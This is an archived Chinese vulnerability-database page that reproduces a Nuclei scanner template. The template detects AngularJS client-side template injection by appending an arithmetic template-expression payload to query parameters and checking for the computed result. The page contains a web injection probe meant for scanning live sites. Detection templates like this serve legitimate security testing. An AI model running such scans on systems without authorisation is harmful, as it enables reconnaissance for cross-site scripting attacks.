---
title: 'angular-client-side-template-injection: Angular Client-side-template-injection'
cve: ''
severity: 高危
type: ''
vendor: ''
product: angular client side template injection
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/csti/angular-client-side-template-injection.yaml
biupoc_url: https://poc.biu.life/ti/QALWX7hzOTioHo04y9x2S-zxKFdKG51Kb0-xZ0_z5NF4xzj3Fz3hGhBcTA1hd-4cf7FTLwAbt10FoNB9_LgowiXHUhaBVhw
references:
- https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection
- https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/15-Testing_for_Client-Side_Template_Injection
- https://github.com/tijme/angularjs-csti-scanner
- https://www.invicti.com/web-application-vulnerabilities/angularjs-client-side-template-injection
- https://github.com/tkmru/client-side-template-injection-sample
- https://hacktricks.wiki/en/pentesting-web/client-side-template-injection-csti.html
- https://hadrian.io/blog/client-side-template-injection-in-gitblit
- https://docs.secureauth.com/1907/en/secureauth-security-advisory---angularjs-client-side-template-injection.html
- https://security.szurek.pl/en/client-side-template-injection/
---

# angular-client-side-template-injection: Angular Client-side-template-injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/QALWX7hzOTioHo04y9x2S-zxKFdKG51Kb0-xZ0_z5NF4xzj3Fz3hGhBcTA1hd-4cf7FTLwAbt10FoNB9_LgowiXHUhaBVhw) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：angular client side template injection
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Detects Angular client-side template injection vulnerability.

## PoC

```yaml
id: angular-client-side-template-injection

info:
  name: Angular Client-side-template-injection
  author: theamanrawat
  severity: high
  description: |
    Detects Angular client-side template injection vulnerability.
  impact: |
    May lead to remote code execution or sensitive data exposure.
  remediation: |
    Sanitize user inputs and avoid using user-controlled data in template rendering.
  reference:
    - https://www.acunetix.com/vulnerabilities/web/angularjs-client-side-template-injection/
    - https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs
  tags: angular,csti,dast,headless,xss,vuln

variables:
  first: "{{rand_int(1000, 9999)}}"
  second: "{{rand_int(1000, 9999)}}"
  result: "{{to_number(first)*to_number(second)}}"

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitload

    payloads:
      payload:
        - '{{concat("{{", "{{first}}*{{second}}", "}}")}}'

    fuzzing:
      - part: query
        type: postfix
        mode: single
        fuzz:
          - "{{payload}}"

    matchers:
      - type: word
        part: body
        words:
          - "{{result}}"
# digest: 4b0a00483046022100a2ac080bb6415a8212391f85928dbb73c39a193590e820a1296630b526de58e9022100e1e54277e619955b67a2f5f872bbb828c405da0080ebebf25cfdf2b1c930eb0a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_angular-client-side-template-injection-angular-client-side-template-injection.yaml`](../../pocs/2025/2025_angular-client-side-template-injection-angular-client-side-template-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/csti/angular-client-side-template-injection.yaml
- https://portswigger.net/web-security/cross-site-scripting/contexts/client-side-template-injection
- https://portswigger.net/research/xss-without-html-client-side-template-injection-with-angularjs
- https://owasp.org/www-project-web-security-testing-guide/latest/4-Web_Application_Security_Testing/11-Client-side_Testing/15-Testing_for_Client-Side_Template_Injection
- https://github.com/tijme/angularjs-csti-scanner
- https://www.invicti.com/web-application-vulnerabilities/angularjs-client-side-template-injection
- https://github.com/tkmru/client-side-template-injection-sample
- https://hacktricks.wiki/en/pentesting-web/client-side-template-injection-csti.html
- https://hadrian.io/blog/client-side-template-injection-in-gitblit
- https://docs.secureauth.com/1907/en/secureauth-security-advisory---angularjs-client-side-template-injection.html
- https://security.szurek.pl/en/client-side-template-injection/
